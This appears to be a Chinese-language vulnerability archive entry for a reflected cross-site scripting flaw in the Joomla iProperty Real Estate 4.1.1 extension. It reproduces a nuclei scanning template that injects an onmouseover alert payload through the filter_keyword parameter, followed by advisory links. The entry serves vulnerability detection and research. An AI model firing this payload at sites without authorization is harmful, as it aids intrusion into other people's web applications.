---
title: 'joomla-iproperty-xss: Joomla iProperty Real Estate 4.1.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla iProperty Real Estate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-iproperty-real-estate-xss.yaml
biupoc_url: https://poc.biu.life/ti/IaoSUp2c1PBcmZYDRVtN8TDg3jQboGJdMrWOA5qCyrFOk-_DGBjlctLMJCNcgIYQ2rrGzbhRX8WCoh7Al2cRvJwoHTU2VsdyHvJnrqhPJd-at_mkCv6-Wi26lVAT
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_iproperty_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2023-54361
- https://www.sentinelone.com/vulnerability-database/cve-2023-54361/
- https://github.com/advisories/GHSA-xmgp-65vp-rxq2
- https://cvefeed.io/vuln/detail/CVE-2023-54361
- https://www.vulncheck.com/advisories/joomla-iproperty-real-estate-reflected-xss-via-filter-keyword
- https://www.exploit-db.com/exploits/51640
---

# joomla-iproperty-xss: Joomla iProperty Real Estate 4.1.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IaoSUp2c1PBcmZYDRVtN8TDg3jQboGJdMrWOA5qCyrFOk-_DGBjlctLMJCNcgIYQ2rrGzbhRX8WCoh7Al2cRvJwoHTU2VsdyHvJnrqhPJd-at_mkCv6-Wi26lVAT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla iProperty Real Estate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla extension iproperty is vulnerable to XSS in GET parameter 'filter_keyword'.

## PoC

```yaml
id: joomla-iproperty-xss

info:
  name: Joomla iProperty Real Estate 4.1.1 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Joomla extension iproperty is vulnerable to XSS in GET parameter 'filter_keyword'.
  reference:
    - https://www.exploit-db.com/exploits/51640
    - https://cxsecurity.com/issue/WLB-2023070076
    - https://extensions.joomla.org/extension/vertical-markets/real-estate/iproperty/
  metadata:
    verified: true
    max-request: 1
  tags: joomla,xss,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/iproperty/property-views/all-properties-with-map?filter_keyword=pihil%22onmouseover=%22alert(document.domain)%22style=%22position:absolute;width:100%;height:100%;top:0;left:0;%22f63m4&option=com_iproperty&view=allproperties&ipquicksearch=1"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'onmouseover="alert(document.domain)"style='
          - 'real estate'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210099df7d29c95c6e8a2b4f1543fd6f69becfb817838b0042330065f7f86c47b41602202cca1381089377c21d156ea6350632a4e476ca9552962c480e872f31c21b601f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-iproperty-xss-joomla-iproperty-real-estate-4-1-1-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-iproperty-xss-joomla-iproperty-real-estate-4-1-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-iproperty-real-estate-xss.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_iproperty_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2023-54361
- https://www.sentinelone.com/vulnerability-database/cve-2023-54361/
- https://github.com/advisories/GHSA-xmgp-65vp-rxq2
- https://cvefeed.io/vuln/detail/CVE-2023-54361
- https://www.vulncheck.com/advisories/joomla-iproperty-real-estate-reflected-xss-via-filter-keyword
- https://www.exploit-db.com/exploits/51640
